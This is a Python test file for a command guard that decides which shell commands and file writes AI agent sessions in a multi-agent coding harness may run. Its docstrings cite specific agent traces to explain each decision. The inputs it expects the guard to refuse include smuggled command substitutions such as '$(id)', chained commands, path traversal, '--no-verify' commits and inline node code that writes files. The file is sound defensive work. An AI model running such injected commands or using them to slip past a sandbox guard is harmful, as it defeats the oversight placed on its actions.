                self.assertIsNotNone(self.v(self.team(rest), "P"))
        self.assertIsNotNone(self.v('git log -1 "T-01..T-04"', "P"))           # no team text value
        self.assertIsNotNone(self.v(self.team('--unit U1 --title "T-01..T-04"'), "WA"))   # no team shape



class G1111QuotedCharsNits(unittest.TestCase):
    """1.11.1 (R-quotedchars): N-1, `%(describe)` makes git spawn `git describe`, so a format with it
    is refused as one with a %G placeholder is; N-2, `!` is refused in a double-quoted commit message
    as in every other quoted part; N-3, the module says the rule assumes bash, not cmd.exe."""

    setUp, tearDown, v = B11PGitShapes.setUp, B11PGitShapes.tearDown, B11PGitShapes.v

    def test_n1_a_describe_placeholder_is_refused_as_a_signature_one_is(self):
        for cmd in ('git log -1 "--format=%(describe)"', "git log -1 --format=%(describe)",
                    "git log -1 '--format=%h %(describe:tags)'", 'git show -s "--pretty=format:%(describe)" HEAD',
                    'git log -1 --format "%(describe)"', "git log -1 '--format=%(describe:match=v*)'"):
            for sid in ("P", "DA", "WA"):
                with self.subTest(cmd=cmd, sid=sid):
                    self.assertIsNotNone(self.v(cmd, sid))
        self.assertIsNone(self.v("git log -1 '--format=%h %(trailers:key=Fixes)'", "P"))

    def test_n2_a_bang_in_a_double_quoted_commit_message_is_refused(self):
        self.assertIsNotNone(self.v('git commit -m "Fix it!"', "WA"))
        self.assertIsNotNone(self.v('git commit -m "a!b"', "WA"))
        self.assertIsNone(self.v("git commit -m 'Fix it!'", "WA"))           # single quotes: text in bash
        self.assertIsNone(self.v('git commit -m "Fix the total (T-01)"', "WA"))

    def test_n3_the_module_says_the_rule_assumes_bash(self):
        doc = standin_guard.__doc__
        self.assertIn("bash", doc)
        self.assertIn("cmd.exe", doc)


class CP22bProductShapes(unittest.TestCase):
    """1.13.0: CP22b's two refused product shapes run, word for word but for the run folder: P's
    `team.py queue add ... --title "--csv flag: ..." --depends T-01` (the title, not --depends, was
    what the guard refused: a value led by `--`), and a worker's `git commit -m ... -m ... -- <paths>`.
    Every refusal that guards safety in the same trace stays: a Write into .git or outside the run,
    compound commands, `git -C`, `git reset`."""

    setUp, tearDown, v = B11PGitShapes.setUp, B11PGitShapes.tearDown, B11PGitShapes.v

    def team(self, rest: str) -> str:
        return (f'python "{(self.work / "genprompt" / "tools").as_posix()}/team.py" queue add --team "ledgerlite" '
                f'--repo "{self.co.as_posix()}" {rest}')

    def test_cp22b_p_queue_add_with_a_dash_led_title_and_depends_runs(self):
        cp22b = ('--unit T-02 --worker "ledgerlite : Worker A" --size Focused --skill slice '
                 '--title "--csv flag: src/cli.js prints the T-01 rows" --depends T-01')
        for sid in ("P", "Pm", "Q", "I"):
            with self.subTest(sid=sid):
                self.assertIsNone(self.v(self.team(cp22b), sid))
        for rest in ('--unit T-02 --title "- csv flag" --depends T-01',
                     "--unit T-02 --title '--csv flag: a=b' --depends T-01",
                     '--unit T-02 --title "x" --depends T-01,T-03'):
            with self.subTest(rest=rest):
                self.assertIsNone(self.v(self.team(rest), "P"))

    def test_a_dash_led_value_argparse_reads_as_an_option_stays_refused(self):
        out = (self.work.parent / "elsewhere").as_posix()
        for rest in ("--unit T-02 --title --csv", '--unit T-02 --title "--csv"', '--unit T-02 --title "--repo=X y"',
                     f'--unit T-02 --title "--file={out} x"', '--unit T-02 --title "-h x"', '--unit T-02 --title "-x y"',
                     '--unit T-02 --title --"csv flag"', '--unit T-02 --worker "--csv flag"',
                     '--unit T-02 --base "--output=x y"', '--unit T-02 --base="--output=x"', '--unit "--x y"',
                     '--unit T-02 --depends --csv', '--unit T-02 --title "--csv flag" "--more words"',
                     '--unit T-02 --title "--csv $(id) x"', '--unit T-02 --title "--csv x/../y"',
                     '--unit T-02 --title="--csv flag"', "--unit T-02 --title=--csv"):     # H-1's = form
            with self.subTest(rest=rest):
                self.assertIsNotNone(self.v(self.team(rest), "P"))
        self.assertIsNotNone(self.v(self.team('--unit T-02 --title "--csv flag"'), "WA"))   # no team shape

    def test_cp22b_worker_commit_with_two_messages_and_paths_runs(self):
        for sid, cmd in (("WA", 'git commit -m "feat: T-01 toCsvRows, one CSV row per line item" -m "Co-Authored-By: '
                                'Claude Haiku 5.5 <noreply@anthropic.com>" -- src/csv.js test/csv.test.js'),
                         ("WB", 'git commit -m "feat: T-03 formatCents groups thousands" -m "Co-Authored-By: Claude '
                                'Haiku 5.5 <noreply@anthropic.com>" -- src/format.js test/format.test.js')):
            for s in (sid, "WC", "WF"):
                with self.subTest(sid=s, cmd=cmd[:40]):
                    self.assertIsNone(self.v(cmd, s))
        for cmd in ('git commit -m "a" -m "b"', "git commit -m 'a' -m 'b' -m 'c'", 'git commit -m "a" -- src/cli.js',
                    "git commit -m 'fix (T-01)!' -- src/cli.js", 'git commit -m "a" -- docs/PLAN.md src/a.b.js'):
            with self.subTest(cmd=cmd):
                self.assertIsNone(self.v(cmd, "WA"))

    def test_a_commit_shape_past_messages_and_inside_paths_stays_refused(self):
        out = (self.work.parent / "elsewhere").as_posix()
        for cmd in ('git commit -m "a" --', 'git commit -m "a" -- ../x', 'git commit -m "a" -- src/../../x',
                    f'git commit -m "a" -- {out}/x', f"git commit -m 'a' -- {self.co.as_posix()}/src/x.js",
                    'git commit -m "a" -- "src/csv.js"', 'git commit -m "a" -- -a', 'git commit -m "a" src/csv.js',
                    'git commit -m "a" --amend', 'git commit --amend -m "a"', 'git commit -a -m "a"',
                    'git commit -m "a" --no-verify -- src/x.js', 'git commit -m "a" -m "$(id)" -- src/x.js',
                    'git commit -m "a" -m "b!" -- src/x.js', 'git commit -m "a" -m -- src/x.js',
                    'git commit -m "a" -m "" -- src/x.js', 'git commit -m "a" -- src/x.js -m "b"',
                    'git commit -m "a" -- src/x.js && git push', 'git commit -m "a" -- src/x.js; ls',
                    'git commit -m "a" -- ~/x', 'git commit -m "a" -- %TEMP%/x', 'git commit -m "a" -- src/*.js',
                    'git commit -m "a" -m x"b" -- src/x.js', 'git commit -F msg.txt -- src/x.js'):
            with self.subTest(cmd=cmd.replace(self.work.parent.as_posix(), "<tmp>")):
                self.assertIsNotNone(self.v(cmd, "WA"))
        for sid in ("P", "PL", "DA", "W0"):                    # no git_write: no commit at all
            with self.subTest(sid=sid):
                self.assertIsNotNone(self.v('git commit -m "a" -m "b" -- src/x.js', sid))

    def test_the_safety_refusals_of_the_same_trace_stay(self):
        co = self.co.as_posix()
        for sid, cmd in (("PL", f"git -C {co} rev-parse --show-toplevel"), ("PL", f"git -C {co} status --short"),
                         ("WA", "git reset -q -- src/csv.js test/csv.test.js"),
                         ("WA", "git rev-parse --show-toplevel && git rev-parse --short HEAD"),
                         ("WB", f"cd {co} && git status --short && git log --oneline -5"),
                         ("PL", "git status --short && ls -la; ls -R src 2>&1")):
            with self.subTest(sid=sid, cmd=cmd.replace(self.work.as_posix(), "<work>")):
                self.assertIsNotNone(self.v(cmd, sid))
        w = str(self.work)
        for path in (f"{co}/.git/T01-COMMIT-MSG.txt", str(self.work.parent / "scratchpad" / "t01-commit-msg.txt")):
            with self.subTest(path=path.replace(w, "<work>")):
                self.assertIsNotNone(standin_guard.verdict("Write", {"file_path": path, "content": "x"}, w,
                                                           "ledgerlite", co, "WA"))


class CP23TeamShapes(unittest.TestCase):
    """1.14.0 (CP23's team haiku trace, R-P23 backlog): the Planner and Worker B checked the two team
    STOP files with `ls -la` (PL.jsonl:19, WB.jsonl:66 and :70), which their sessions had no shape
    for; each refusal counted against the setup row's denial cap. A bare `ls` of STOP-file paths
    only is read-only and names nothing but `<work>/homes/<home>/teams/[<team>/]STOP`, so it runs
    for every session with a shell (stop_ls). Everything else of the same trace stays refused:
    WB.jsonl:59's `ls ...; echo "exit=$?"` (compound), PL.jsonl:106's `node -e "..."` (inline code
    cannot be shown read-only), and any other path, glob, redirection or a write."""

    setUp, tearDown, v = B11PGitShapes.setUp, B11PGitShapes.tearDown, B11PGitShapes.v

    def stops(self) -> tuple[str, str]:
        teams = (self.work / "homes" / "P" / "teams").as_posix()
        return f"{teams}/ledgerlite@ledgerlite/STOP", f"{teams}/STOP"

    def test_cp23_ls_of_the_stop_files_runs_for_the_team_sessions(self):
        lane, every = self.stops()
        for cmd in (f'ls -la "{lane}" "{every}"',                         # PL.jsonl:19, word for word
                    f'ls -la "{lane}"', f'ls -la "{every}"',              # WB.jsonl:66, :70
                    f"ls {every}", f"ls -l '{every}'", f'ls "{every}" "{lane}"'):
            for sid in ("PL", "DA", "WA", "WB", "WC", "WF", "P", "Pm"):
                with self.subTest(sid=sid, cmd=cmd.replace(self.work.as_posix(), "<work>")):
                    self.assertIsNone(self.v(cmd, sid))

    def test_the_rest_of_the_same_trace_and_near_shapes_stay_refused(self):
        lane, every = self.stops()
        teams = (self.work / "homes" / "P" / "teams").as_posix()
        out = (self.work.parent / "homes" / "P" / "teams" / "STOP").as_posix()
        node = ("node -e \"const {formatCents}=require('./src/format');console.log(formatCents(123450))\"")
        for cmd in (f'ls -la "{lane}" "{every}"; echo "exit=$?"',          # WB.jsonl:59
                    node, "node src/cli.js", "node -e \"require('fs').writeFileSync('x','y')\"",
                    f'ls -la "{lane}" > x.txt', f'ls -la "{lane}" 2>&1', f'ls -la "{lane}" | cat',
                    f'ls -la "{lane}" && ls', f'ls -la "{teams}"', f'ls -la "{teams}/*/STOP"',
                    f'ls -la "{teams}/ledgerlite@ledgerlite/STOP.md"', f'ls -la "{teams}/a/b/STOP"',
                    f'ls -la "{teams}/ledgerlite@ledgerlite/../STOP"', f'ls -la "{out}"', "ls -la",
                    f'ls -la "{lane}" src', f'ls -la "{lane}" -R', "ls -la ~/.genprompt/teams/STOP",
                    f'ls --color "{lane}"', f'cat "{lane}"', f'test -e "{lane}"', f'stat "{lane}"',
                    f'ls -la "{(self.work / "a" / "ledgerlite" / "STOP").as_posix()}"'):
            for sid in ("PL", "WA", "WB"):
                with self.subTest(sid=sid, cmd=cmd.replace(self.work.parent.as_posix(), "<tmp>")):
                    self.assertIsNotNone(self.v(cmd, sid))
        for sid in ("X2", "XA", "O", "I", "W0"):                  # no shell, or no ls shape at all
            with self.subTest(sid=sid):
                self.assertIsNotNone(self.v(f'ls -la "{lane}"', sid))

    def test_a_write_to_a_stop_path_stays_refused(self):
        lane, _every = self.stops()
        for sid in ("PL", "WA", "WB", "P"):
            with self.subTest(sid=sid):
                self.assertIsNotNone(standin_guard.verdict("Bash", {"command": f'touch "{lane}"'}, str(self.work),
                                                           "ledgerlite", str(self.co), sid))


if __name__ == "__main__":
    unittest.main()
